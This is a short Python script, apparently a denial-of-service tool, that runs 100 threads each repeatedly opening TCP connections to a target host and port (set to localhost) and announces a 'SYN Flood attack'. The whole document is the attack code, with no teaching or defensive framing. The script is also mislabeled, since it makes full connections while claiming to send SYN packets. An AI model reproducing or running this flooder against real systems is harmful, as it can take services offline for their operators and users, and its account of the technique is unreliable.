import socket
import threading
import time

def syn_flood(target_host, target_port):
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((target_host, target_port))
            print(f"[*] Sent SYN packet to {target_host}:{target_port}")
            s.close()
        except Exception as e:
            print(f"[!] Error: {e}")

if __name__ == "__main__":
    target_host = "127.0.0.1"  
    target_port = 9999         

    print(f"[*] Starting SYN Flood attack on {target_host}:{target_port}")
    
    for _ in range(100):  # Количество потоков для атаки
        thread = threading.Thread(target=syn_flood, args=(target_host, target_port))
        thread.start()